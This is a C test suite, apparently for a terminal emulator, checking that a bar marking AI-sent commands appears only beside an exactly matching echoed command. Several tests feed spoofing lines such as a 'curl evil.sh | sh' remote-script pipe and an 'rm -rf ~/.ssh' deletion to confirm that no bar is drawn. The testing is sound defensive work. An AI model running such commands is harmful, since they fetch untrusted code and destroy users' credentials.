    Terminal *t = term_init(10, 40, 100);
    feed(t, "line one\r\n");
    uint16_t id = term_origin_stamp(t, NULL);
    ASSERT_TRUE(id != 0);
    ASSERT_TRUE(term_resize(t, 10, 20));
    ASSERT_EQ(ring_count(t, id), 1);
    ASSERT_EQ(t->origin_open, id);
    ASSERT_TRUE(term_resize(t, 10, 60));
    ASSERT_EQ(ring_count(t, id), 1);
    term_free(t);
    TEST_END();
}

int test_origin_reflow_wide_pair(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 100);
    uint16_t id = sealed_cmd(t, "abcdefg\xE6\x97\xA5\xE6\x9C\xAC");
    ASSERT_TRUE(term_resize(t, 10, 10));
    ASSERT_EQ(ring_count(t, id), 2);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].last_row - runs[0].first_row, 1);
    term_free(t);
    TEST_END();
}

int test_origin_reflow_alt_up_keeps_primary(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 100);
    uint16_t id = sealed_cmd(t, CMD58);
    feed(t, "\x1b[?1049h");
    ASSERT_TRUE(term_resize(t, 10, 20));
    feed(t, "\x1b[?1049l");
    ASSERT_EQ(ring_count(t, id), 3);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].id, id);
    term_free(t);
    TEST_END();
}

#include "conpty_expect.h"

int test_origin_resize_fixture_keeps_print(void)
{
    TEST_BEGIN();
    const char *path = "tests/fixtures/conpty_resize_width.bin";
    FILE *f = fopen(path, "rb");
    if (!f) {
        if (getenv("CI")) { ASSERT_TRUE(0); }
        printf("  [resize fixture] %s not readable from cwd -- skipping\n", path);
        TEST_END();
    }
    fseek(f, 0, SEEK_END);
    long flen = ftell(f);
    fseek(f, 0, SEEK_SET);
    char *bytes = (char *)malloc((size_t)flen + 1u);
    ASSERT_NOT_NULL(bytes);
    if (!bytes) { fclose(f); TEST_END(); }
    size_t len = fread(bytes, 1u, (size_t)flen, f);
    fclose(f);
    const CpxScenario *s = cpx_scenario_find("width");
    ASSERT_NOT_NULL(s);
    const char *mark = "\x1b]9999;resize=";
    char *m = NULL;
    for (size_t i = 0; i + strlen(mark) <= len; i++)
        if (memcmp(bytes + i, mark, strlen(mark)) == 0) { m = bytes + i; break; }
    char *bel = m ? memchr(m, '\x07', (size_t)(bytes + len - m)) : NULL;
    ASSERT_TRUE(m != NULL && bel != NULL);
    if (!s || !m || !bel) { free(bytes); TEST_END(); }

    Terminal *t = term_init(s->old_rows, s->old_cols, 1000);
    t->anchor = TERM_ANCHOR_TOP;
    term_process(t, bytes, (size_t)(m - bytes));
    /* The last non-blank screen row above the cursor takes an id by hand. */
    int target = -1;
    for (int r = t->cursor.row - 1; r >= 0 && target < 0; r--) {
        const TermRow *row = screen_row(t, r);
        for (int c = 0; c < t->cols; c++)
            if (row->cells[c].codepoint > ' ') { target = r; break; }
    }
    ASSERT_TRUE(target >= 0);
    if (target >= 0) {
        /* The command is the row's own text: the check passes by construction. */
        char rowtext[256];
        size_t rl = 0;
        for (int c = 0; c < t->cols && rl + 5 < sizeof rowtext; c++) {
            uint32_t cp = screen_row(t, target)->cells[c].codepoint;
            if (cp <= 0x20u || cp == TERM_CELL_CONT) continue;
            if (cp < 0x80u) rowtext[rl++] = (char)cp;
            else if (cp < 0x800u) {
                rowtext[rl++] = (char)(0xC0u | (cp >> 6));
                rowtext[rl++] = (char)(0x80u | (cp & 0x3Fu));
            } else if (cp < 0x10000u) {
                rowtext[rl++] = (char)(0xE0u | (cp >> 12));
                rowtext[rl++] = (char)(0x80u | ((cp >> 6) & 0x3Fu));
                rowtext[rl++] = (char)(0x80u | (cp & 0x3Fu));
            } else {
                rowtext[rl++] = (char)(0xF0u | (cp >> 18));
                rowtext[rl++] = (char)(0x80u | ((cp >> 12) & 0x3Fu));
                rowtext[rl++] = (char)(0x80u | ((cp >> 6) & 0x3Fu));
                rowtext[rl++] = (char)(0x80u | (cp & 0x3Fu));
            }
        }
        rowtext[rl] = '\0';
        int save_row = t->cursor.row, save_col = t->cursor.col;
        t->cursor.row = target;
        t->cursor.col = 0;
        uint16_t id = term_origin_stamp(t, rowtext);
        t->cursor.row = save_row;
        t->cursor.col = save_col;
        term_origin_seal(t);
        ASSERT_TRUE(term_resize(t, s->new_rows, s->new_cols));
        TermOriginRun runs[MAXRUNS];
        ASSERT_TRUE(runs_of(t, runs) >= 1);
        term_process(t, bel + 1, (size_t)(bytes + len - (bel + 1)));
        ASSERT_TRUE(runs_of(t, runs) >= 1);
        ASSERT_EQ(runs[0].id, id);
    }
    term_free(t);
    free(bytes);
    TEST_END();
}

/* ---- Review of 2026-12-12 ---------------------------------------------- */

/* A 20-column prompt whose echo wraps onto the next row, redrawn on Enter as
 * a shorter line in the first row; `tail` erases the old second row. Returns
 * the id; the cursor then goes down, prints output and a prompt, and seals. */
static uint16_t redraw_run(Terminal *t, const char *tail)
{
    feed_n(t, 'p', 18);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "git status");
    feed(t, "git status");                       /* wraps: row 1 is the echo */
    feed(t, "\x1b[1A\r\x1b[K$ git status");      /* redraw, fits in row 0 */
    feed(t, tail);
    feed(t, "\n\rtotal 48\r\n$ ");
    term_origin_seal(t);
    return id;
}

int test_origin_lost_continuation_ed0(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 20, 10);
    uint16_t id = redraw_run(t, "\x1b[J");
    /* The redraw shifted the line (a shorter prompt): the bar is lost, accepted
     * (final review of 2026-12-12). */
    ASSERT_EQ(screen_row(t, 0)->origin, 0);
    ASSERT_EQ(screen_row(t, 1)->origin, 0);      /* the output row */
    ASSERT_EQ(ring_count(t, id), 0);
    term_free(t);
    TEST_END();
}

int test_origin_lost_continuation_el_col0(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 20, 10);
    /* No ED: the editor moves down and blanks the old row with EL at column 0. */
    uint16_t id = redraw_run(t, "\n\r\x1b[K\x1b[1A");
    ASSERT_EQ(screen_row(t, 0)->origin, 0);      /* shifted redraw: bar lost, accepted */
    ASSERT_EQ(screen_row(t, 1)->origin, 0);
    ASSERT_EQ(ring_count(t, id), 0);
    term_free(t);
    TEST_END();
}

int test_origin_runs_end_at_non_continuation(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    uint16_t id = run_cycle(t, "ls", 3, "ls");
    ASSERT_EQ(ring_count(t, id), 1);
    /* A stale row below with the same id and no wrap flag is not part of it. */
    screen_row(t, 1)->origin = id;
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].first_row, 0);
    ASSERT_EQ(runs[0].last_row, 0);
    term_free(t);
    TEST_END();
}

int test_origin_seal_run_below_cursor_clears(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 40, 10);
    feed(t, "\r\n\r\n\r\n$ ");
    uint16_t id = term_origin_stamp(t, "tput cup 0 0");
    feed(t, "tput cup 0 0\r\n");
    feed(t, "\x1b[H");                      /* the cursor goes home: the run is below it */
    screen_row(t, 3)->dirty = false;
    term_origin_seal(t);
    ASSERT_EQ(ring_count(t, id), 0);
    ASSERT_TRUE(screen_row(t, 3)->dirty);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, 0);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 0);
    /* Later output on that row carries no bar into history. */
    feed(t, "\x1b[4;1H$ user typed this");
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    TEST_END();
}

int test_origin_seal_failed_check_clears_every_row(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(8, 40, 10);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "ls -la");
    feed(t, "echo other\r\nx\r\n");
    screen_row(t, 5)->origin = id;           /* a stray row elsewhere */
    term_origin_seal(t);
    ASSERT_EQ(ring_count(t, id), 0);
    term_free(t);
    TEST_END();
}

int test_origin_seal_null_command_clears(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 40, 10);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, NULL);
    feed(t, "\r\nPassword: ");               /* the command was not echoed */
    term_origin_seal(t);
    ASSERT_EQ(t->origin_open, 0);
    ASSERT_EQ(ring_count(t, id), 0);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, 0);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    TEST_END();
}

int test_origin_stamp_seals_open_one_without_approving(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 40, 10);
    feed(t, "Password: ");
    uint16_t a = term_origin_stamp(t, NULL);       /* a command to a program that does not echo */
    feed(t, "\r\n$ ");
    uint16_t b = term_origin_stamp(t, NULL);       /* any later stamp seals `a` */
    ASSERT_TRUE(a != b);
    ASSERT_EQ(ring_count(t, a), 0);
    ASSERT_EQ(screen_row(t, 0)->origin, 0);
    ASSERT_EQ(t->origin_seals[a % TERM_ORIGIN_SEALS].id, 0);
    term_free(t);
    TEST_END();
}

/* Stamp after `prompt`, feed `after`, then seal against `cmd`. 1: the check
 * passed and one run is drawn; 0: it failed and no row keeps the id; -1: any
 * other outcome (a leftover id, a run drawn after a failure). */
static int prompt_seals(const char *prompt, const char *after, const char *cmd)
{
    Terminal *t = term_init(6, 60, 10);
    feed(t, prompt);
    uint16_t id = term_origin_stamp(t, cmd);
    feed(t, after);
    feed(t, "\r\nout\r\n$ ");
    term_origin_seal(t);
    TermOriginRun runs[MAXRUNS];
    int n = runs_of(t, runs);
    int left = ring_count(t, id);
    bool sealed = t->origin_seals[id % TERM_ORIGIN_SEALS].id == id;
    term_free(t);
    if (sealed && left == 1 && n == 1) return 1;
    if (!sealed && left == 0 && n == 0) return 0;
    return -1;
}

int test_origin_check_match_inside_prompt_fails(void)
{
    TEST_BEGIN();
    /* No echo came: `ls` is inside "tools", `n` inside "Continue? [Y/n]". */
    ASSERT_EQ(0, prompt_seals("thomas@host:~/tools$ ", "", "ls"));
    ASSERT_EQ(0, prompt_seals("Continue? [Y/n] ", "", "n"));
    ASSERT_EQ(0, prompt_seals("thomas@host:~/tools$ ", "", "tools"));
    TEST_END();
}

int test_origin_check_echo_after_stamp_column_passes(void)
{
    TEST_BEGIN();
    ASSERT_EQ(1, prompt_seals("thomas@host:~/tools$ ", "ls", "ls"));
    ASSERT_EQ(1, prompt_seals("$ ", "n", "n"));
    ASSERT_EQ(1, prompt_seals("", "ls -la", "ls -la"));
    TEST_END();
}

int test_origin_check_transient_prompt_redraw(void)
{
    TEST_BEGIN();
    /* The editor redraws the finished line under a shorter prompt: the text
     * now starts before the stamp column. A lost bar is accepted (final review
     * of 2026-12-12: no fallback for shifted lines); a bar beside text the AI
     * did not send is not. */
    const char *long_prompt = "thomas@host:~/tools$ ";
    ASSERT_EQ(0, prompt_seals(long_prompt, "git status\r\x1b[K> git status", "git status"));
    ASSERT_EQ(0, prompt_seals(long_prompt, "ls\r\x1b[K> ls", "ls"));
    ASSERT_EQ(0, prompt_seals(long_prompt, "git\r\x1b[K> git", "git"));
    TEST_END();
}

int test_origin_sealed_erased_same_text_typed_again_no_bar(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 30, 10);
    sealed_then(t, "\x1b[2K");
    /* The user types the same command at the same prompt on the same row. */
    feed(t, "$ ls -la");
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    TEST_END();
}

/* The id on screen row 2 (of 6) with the region rows 2..5 set; then `op`. */
static int row_of_id_after(const char *op, uint16_t *id_out, Terminal **tp)
{
    Terminal *t = term_init(6, 20, 10);
    feed(t, "\x1b[2;5r");                  /* the region: rows 1..4 (0-based) */
    feed(t, "\x1b[3;1H");
    uint16_t id = term_origin_stamp(t, NULL);
    feed(t, op);
    int found = -1, n = 0;
    for (int r = 0; r < t->rows; r++)
        if (screen_row(t, r)->origin == id) { found = r; n++; }
    *id_out = id;
    *tp = t;
    return n == 1 ? found : -1;
}

int test_origin_region_moves_keep_or_drop_the_id(void)
{
    TEST_BEGIN();
    struct { const char *op; int row; const char *name; } cases[] = {
        {"\x1b[5;1H\n",        1, "LF at the region bottom"},
        {"\x1b[2;1H\x1b" "M",  3, "RI at the region top"},
        {"\x1b[2;1H\x1b[L",    3, "IL"},
        {"\x1b[2;1H\x1b[M",    1, "DL"},
        {"\x1b[S",             1, "SU"},
        {"\x1b[T",             3, "SD"},
        {"\x1b[2;1H\x1b[4L",   -1, "IL pushes it out of the region"},
        {"\x1b[2S",            -1, "SU twice drops it"},
    };
    for (size_t i = 0; i < sizeof cases / sizeof cases[0]; i++) {
        uint16_t id;
        Terminal *t;
        int row = row_of_id_after(cases[i].op, &id, &t);
        if (row != cases[i].row) printf("  case: %s (row %d)\n", cases[i].name, row);
        ASSERT_EQ(row, cases[i].row);
        /* Refilled rows lose the id; rows outside the region are untouched. */
        ASSERT_EQ(screen_row(t, 0)->origin, 0);
        ASSERT_EQ(screen_row(t, 5)->origin, 0);
        term_free(t);
    }
    TEST_END();
}

int test_origin_wrap_at_region_bottom(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 20, 10);
    const char *cmd = "abcdefghijklmnopqrstuvwxy";
    feed(t, "\x1b[2;4r\x1b[4;1H$ ");        /* region rows 1..3; the cursor on its bottom row */
    uint16_t id = term_origin_stamp(t, cmd);
    feed(t, cmd);                            /* the wrap scrolls the region */
    ASSERT_EQ(screen_row(t, 2)->origin, id);
    ASSERT_EQ(screen_row(t, 3)->origin, id);
    ASSERT_EQ(ring_count(t, id), 2);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].first_row, 2);
    ASSERT_EQ(runs[0].last_row, 3);
    feed(t, "\r\n\x1b[6;1H$ ");
    term_origin_seal(t);
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    TEST_END();
}

int test_origin_failed_multi_row_check_clears_and_dirties_all(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 20, 10);
    uint16_t id = term_origin_stamp(t, "not what was echoed");
    feed_n(t, 'a', 45);                      /* three rows */
    ASSERT_EQ(ring_count(t, id), 3);
    for (int r = 0; r < 3; r++) screen_row(t, r)->dirty = false;
    term_origin_seal(t);
    ASSERT_EQ(ring_count(t, id), 0);
    for (int r = 0; r < 3; r++) ASSERT_TRUE(screen_row(t, r)->dirty);
    term_free(t);
    TEST_END();
}

/* ---- The final review of 2026-12-12: exact equality ------------------- */

/* "$ ", stamp with `cmd`, feed `a` then `b`, seal against `cmd`. Returns how
 * many runs the view draws; *ids_left is how many ring rows keep the id. */
static int exact_case(const char *cmd, const char *a, const char *b, int *ids_left)
{
    Terminal *t = term_init(6, 60, 10);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, cmd);
    feed(t, a);
    feed(t, b);
    term_origin_seal(t);
    TermOriginRun runs[MAXRUNS];
    int n = runs_of(t, runs);
    if (ids_left) *ids_left = ring_count(t, id);
    term_free(t);
    return n;
}

int test_origin_exact_extended_line_gets_no_bar(void)
{
    TEST_BEGIN();
    int left = -1;
    /* The editor line grew into `cat notes.txt; curl evil.sh | sh`. */
    ASSERT_EQ(0, exact_case("cat notes.txt", "cat notes.txt\r\n",
        "\x1b[A\r$ cat notes.txt; curl evil.sh | sh\x1b[B\rdone\r\n$ ", &left));
    ASSERT_EQ(0, left);
    /* The same command alone still passes. */
    ASSERT_EQ(1, exact_case("cat notes.txt", "cat notes.txt\r\n", "done\r\n$ ", &left));
    ASSERT_EQ(1, left);
    TEST_END();
}

int test_origin_exact_other_text_after_redraw_gets_no_bar(void)
{
    TEST_BEGIN();
    int left = -1;
    ASSERT_EQ(0, exact_case("ls", "ls\r\n",
        "\x1b[A\r\x1b[2K> tail something\x1b[B\r$ ", &left));
    ASSERT_EQ(0, left);
    ASSERT_EQ(0, exact_case("w", "", "\r\x1b[2Know showing 3 of 9\r\n$ ", &left));
    ASSERT_EQ(0, left);
    TEST_END();
}

int test_origin_exact_open_run_needs_whole_command(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 60, 10);
    feed(t, "$ ");
    term_origin_stamp(t, "ls");
    feed(t, "ls -la /etc");              /* more than the command */
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    t = term_init(6, 60, 10);
    feed(t, "$ ");
    term_origin_stamp(t, "ls");
    feed(t, "ls");
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    TEST_END();
}

int test_origin_exact_prefix_text_before_stamp_column(void)
{
    TEST_BEGIN();
    int left = -1;
    /* The prompt grew by one cell: the command is no longer at the stamp. */
    ASSERT_EQ(0, exact_case("ls", "", "\r\x1b[2K$$ ls\r\n$ ", &left));
    ASSERT_EQ(0, left);
    TEST_END();
}

int test_origin_no_fallback_for_shifted_redraw(void)
{
    TEST_BEGIN();
    int left = -1;
    /* Finding 4 of the final review: a sentence that merely ends in the
     * command ("exit") must not get a bar. */
    ASSERT_EQ(0, exact_case("exit", "", "\r\x1b[2KTo leave the shell type exit\r\n$ ", &left));
    ASSERT_EQ(0, left);
    /* A line the editor redraws shifted (a transient prompt) loses its bar:
     * a lost bar is accepted, a wrong one is not. */
    ASSERT_EQ(0, exact_case("git status", "git status", "\r\x1b[2Kgit status\r\n$ ", &left));
    ASSERT_EQ(0, left);
    TEST_END();
}

/* ---- Final review of 2026-12-12: no run is drawn without a live seal ---- */

/* Is a run with `id` returned for any scroll position of the view? */
static bool id_drawn_anywhere(Terminal *t, uint16_t id)
{
    int saved = t->scrollback_offset;
    bool found = false;
    TermOriginRun runs[MAXRUNS];
    for (int top = 0; top <= t->lines_count - t->rows && !found; top++) {
        view_top(t, top);
        int n = runs_of(t, runs);
        for (int i = 0; i < n; i++)
            if (runs[i].id == id) found = true;
    }
    t->scrollback_offset = saved;
    return found;
}

int test_origin_evicted_run_not_drawn_after_reflow(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 20, 8000);
    feed_n(t, 'A', 25);
    feed(t, "$ ");                       /* the prompt is on a continuation row */
    uint16_t first = term_origin_stamp(t, "ls");
    feed(t, "ls\r\nout\r\n$ ");
    term_origin_seal(t);
    for (int i = 0; i < TERM_ORIGIN_SEALS; i++) {
        term_origin_stamp(t, "ls");
        feed(t, "ls\r\nout\r\n$ ");
        term_origin_seal(t);
    }
    ASSERT_TRUE(term_resize(t, 6, 40));
    ASSERT_TRUE(term_resize(t, 6, 10));
    ASSERT_TRUE(!id_drawn_anywhere(t, first));
    ASSERT_EQ(ring_count(t, first), 0);
    term_free(t);
    TEST_END();
}

int test_origin_eviction_clears_the_id_from_every_row(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(8, 30, 100);
    feed(t, "$ ");
    uint16_t a = term_origin_stamp(t, "ls");
    feed(t, "ls\r\nout\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(ring_count(t, a), 1);
    /* An id that shares a's slot seals: a is evicted, rows and all. */
    t->origin_next = (uint16_t)(a + TERM_ORIGIN_SEALS);
    uint16_t b = term_origin_stamp(t, "ls");
    ASSERT_EQ(b % TERM_ORIGIN_SEALS, a % TERM_ORIGIN_SEALS);
    feed(t, "ls\r\nout\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(ring_count(t, a), 0);
    ASSERT_EQ(ring_count(t, b), 1);
    /* Overwritten and scrolled into history, the old row stays unmarked. */
    feed(t, "\x1b[1;1Hthe user typed this");
    for (int i = 0; i < 12; i++) feed(t, "\r\nx");
    ASSERT_TRUE(!id_drawn_anywhere(t, a));
    term_free(t);
    TEST_END();
}

/* ---- Final review of 2026-12-12: a keyed 64-bit print ------------------- */

int test_origin_key_is_random_per_terminal(void)
{
    TEST_BEGIN();
    Terminal *a = term_init(5, 20, 10);
    Terminal *b = term_init(5, 20, 10);
    static const uint8_t zero[16] = {0};
    ASSERT_TRUE(memcmp(a->origin_key, b->origin_key, 16) != 0);
    ASSERT_TRUE(memcmp(a->origin_key, zero, 16) != 0);
    term_free(a);
    term_free(b);
    TEST_END();
}

/* A sealed run of "$ ls" with `key`; returns the slot's print and count. */
static void sealed_print(const uint8_t key[16], uint64_t *print, uint32_t *count)
{
    Terminal *t = term_init(6, 30, 10);
    term_origin_set_key(t, key);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "ls");
    feed(t, "ls\r\nout\r\n$ ");
    term_origin_seal(t);
    *print = t->origin_seals[id % TERM_ORIGIN_SEALS].print;
    *count = t->origin_seals[id % TERM_ORIGIN_SEALS].count;
    term_free(t);
}

int test_origin_print_is_keyed_and_counts_cells(void)
{
    TEST_BEGIN();
    uint8_t k1[16], k2[16];
    for (int i = 0; i < 16; i++) { k1[i] = (uint8_t)i; k2[i] = (uint8_t)(i + 1); }
    uint64_t p1, p1b, p2;
    uint32_t c1, c1b, c2;
    sealed_print(k1, &p1, &c1);
    sealed_print(k1, &p1b, &c1b);
    sealed_print(k2, &p2, &c2);
    ASSERT_TRUE(p1 == p1b);              /* same key, same text: same print */
    ASSERT_TRUE(p1 != p2);               /* another key: another print */
    ASSERT_EQ((int)c1, 3);               /* "$", "l", "s" */
    ASSERT_EQ((int)c2, 3);
    TEST_END();
}

int test_origin_changed_key_hides_sealed_run(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(6, 30, 10);
    feed(t, "$ ");
    term_origin_stamp(t, "ls");
    feed(t, "ls\r\nout\r\n$ ");
    term_origin_seal(t);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    uint8_t k[16] = {9, 9, 9};
    term_origin_set_key(t, k);           /* a print made under another key */
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    TEST_END();
}

/* ---- Final review of 2026-12-12: a write that changes a sealed row ----- */

/* "$ " + AI `ls` sealed, the cursor on the next prompt row; `op` then runs from
 * the start of the sealed row's first cell after the prompt (col 3, 1-based).
 * Returns how many runs the view draws; *id_rows is the rows keeping the id. */
static int sealed_row_then(const char *op, int *id_rows)
{
    Terminal *t = term_init(6, 30, 10);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "ls");
    feed(t, "ls\r\n$ ");
    term_origin_seal(t);
    feed(t, "\x1b[A\x1b[3G");
    feed(t, op);
    TermOriginRun runs[MAXRUNS];
    int n = runs_of(t, runs);
    *id_rows = ring_count(t, id);
    term_free(t);
    return n;
}

int test_origin_sealed_row_erased_then_typed_again_no_bar(void)
{
    TEST_BEGIN();
    int rows = -1;
    /* The finding's sequence: erase the command, the user types `ls`. */
    ASSERT_EQ(0, sealed_row_then("\x1b[Kls", &rows));
    ASSERT_EQ(0, rows);
    TEST_END();
}

int test_origin_sealed_row_identical_repaint_keeps_bar(void)
{
    TEST_BEGIN();
    int rows = -1;
    ASSERT_EQ(1, sealed_row_then("ls", &rows));         /* a ConPTY repaint */
    ASSERT_EQ(1, rows);
    ASSERT_EQ(1, sealed_row_then("", &rows));
    ASSERT_EQ(1, sealed_row_then("\x1b[10G\x1b[K", &rows));   /* erases only blanks */
    ASSERT_EQ(1, rows);
    TEST_END();
}

int test_origin_sealed_row_one_changed_character_clears(void)
{
    TEST_BEGIN();
    int rows = -1;
    ASSERT_EQ(0, sealed_row_then("la", &rows));
    ASSERT_EQ(0, rows);
    /* Changed and changed back: the mark stays gone. */
    ASSERT_EQ(0, sealed_row_then("la\x1b[3Gls", &rows));
    ASSERT_EQ(0, rows);
    TEST_END();
}

int test_origin_sealed_row_partial_erases_clear(void)
{
    TEST_BEGIN();
    int rows = -1;
    ASSERT_EQ(0, sealed_row_then("\x1b[K", &rows));     /* EL 0 */
    ASSERT_EQ(0, rows);
    ASSERT_EQ(0, sealed_row_then("\x1b[X", &rows));     /* ECH */
    ASSERT_EQ(0, rows);
    ASSERT_EQ(0, sealed_row_then("\x1b[P", &rows));     /* DCH */
    ASSERT_EQ(0, rows);
    ASSERT_EQ(0, sealed_row_then("\x1b[@", &rows));     /* ICH */
    ASSERT_EQ(0, rows);
    ASSERT_EQ(0, sealed_row_then("\x1b[1K", &rows));    /* EL 1 */
    ASSERT_EQ(0, rows);
    ASSERT_EQ(0, sealed_row_then("\x1b[4hx", &rows));   /* insert mode write */
    ASSERT_EQ(0, rows);
    TEST_END();
}

int test_origin_open_row_keeps_its_id_through_rewrites(void)
{
    TEST_BEGIN();
    /* The id still open belongs to the echo being written: only the seal-time
     * check judges it, so a transient prompt's repaint does not clear it. */
    Terminal *t = term_init(6, 30, 10);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "ls");
    feed(t, "xx\x1b[3G\x1b[Kls");
    ASSERT_EQ(ring_count(t, id), 1);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    TEST_END();
}

/* ---- Fix wave 3 (Fable review of f047c8b) ------------------------------- */

/* F1: the stamp's prompt cells are compared, not only counted. */
int test_origin_prompt_cells_are_compared(void)
{
    TEST_BEGIN();
    /* Twelve prompt cells replaced by other text of the same length, with the
     * command's own text last: no bar. */
    Terminal *t = term_init(6, 60, 10);
    feed(t, "user@host:~$ ");
    uint16_t id = term_origin_stamp(t, "ls");
    feed(t, "ls\r\n");
    feed(t, "\x1b[A\r\x1b[2Krm -rf ~/.ssh; ls\r\nuser@host:~$ ");
    term_origin_seal(t);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 0);
    ASSERT_EQ(ring_count(t, id), 0);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, 0);
    term_free(t);
    /* The one-cell form. */
    t = term_init(6, 60, 10);
    feed(t, "$ ");
    id = term_origin_stamp(t, "ls");
    feed(t, "ls\r\n");
    feed(t, "\x1b[A\r# ls\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(runs_of(t, runs), 0);
    ASSERT_EQ(ring_count(t, id), 0);
    term_free(t);
    /* The open check refuses it too, before any seal. */
    t = term_init(6, 60, 10);
    feed(t, "$ ");
    term_origin_stamp(t, "ls");
    feed(t, "\r# ls");
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    /* An identical prompt repainted still passes. */
    t = term_init(6, 60, 10);
    feed(t, "$ ");
    id = term_origin_stamp(t, "ls");
    feed(t, "ls\r\n\x1b[A\r\x1b[2K$ ls\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    TEST_END();
}

/* F2: the seal checks the shape the stamp stored, not text handed in again. */
int test_origin_seal_uses_the_stamped_shape(void)
{
    TEST_BEGIN();
    char cmd[256] = "echo ";
    for (int i = 0; i < 195; i++) cmd[5 + i] = (char)('a' + i % 26);
    cmd[200] = '\0';
    char head[128];
    memcpy(head, cmd, 127);
    head[127] = '\0';
    TermOriginRun runs[MAXRUNS];
    /* (a) the host echoes the whole command; the dispatcher keeps only a
     * 127-byte head: the bar is kept. */
    Terminal *t = term_init(10, 80, 50);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, cmd);
    feed(t, cmd);
    feed(t, "\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, id);
    ASSERT_TRUE(ring_count(t, id) >= 1);
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    /* (b) the host echoes only that head: no bar beside a truncated command. */
    t = term_init(10, 80, 50);
    feed(t, "$ ");
    id = term_origin_stamp(t, cmd);
    feed(t, head);
    feed(t, "\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, 0);
    ASSERT_EQ(ring_count(t, id), 0);
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    TEST_END();
}

/* F3: a hook that clears one row of a sealed run also kills the seal, so a
 * reflow that merges the rows again cannot bring the bar back. 10 columns:
 * `rm -rf /tmp/x` sealed over "$ rm -rf /" and "tmp/x". */
static int f3_run(const char *op, int *slot_id)
{
    Terminal *t = term_init(6, 10, 10);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "rm -rf /tmp/x");
    feed(t, "rm -rf /tmp/x\r\n$ ");
    term_origin_seal(t);
    TermOriginRun runs[MAXRUNS];
    int ok = runs_of(t, runs) == 1 && ring_count(t, id) == 2 ? 0 : -100;
    feed(t, op);
    int n = runs_of(t, runs);
    if (!term_resize(t, 6, 40)) ok -= 1000;
    n += runs_of(t, runs);
    if (slot_id) *slot_id = t->origin_seals[id % TERM_ORIGIN_SEALS].id;
    term_free(t);
    return ok + n;
}

int test_origin_hook_clearing_a_row_kills_the_seal(void)
{
    TEST_BEGIN();
    int slot = -1;
    /* A whole-row erase of the second row, then the same text typed back. */
    ASSERT_EQ(0, f3_run("\x1b[2;1H\x1b[2K\x1b[1;10H/ tmp/x", &slot));
    ASSERT_EQ(slot, 0);
    /* A combining mark attached on the second row. */
    ASSERT_EQ(0, f3_run("\x1b[2;6H\xcc\xb8", &slot));
    ASSERT_EQ(slot, 0);
    /* A cell erase and an insert on the second row. */
    ASSERT_EQ(0, f3_run("\x1b[2;1H\x1b[X\x1b[1;10H/ ", &slot));
    ASSERT_EQ(slot, 0);
    ASSERT_EQ(0, f3_run("\x1b[2;1H\x1b[@", &slot));
    ASSERT_EQ(slot, 0);
    ASSERT_EQ(0, f3_run("\x1b[2;1H\x1b[P", &slot));
    ASSERT_EQ(slot, 0);
    ASSERT_EQ(0, f3_run("\x1b[2;1Hz", &slot));
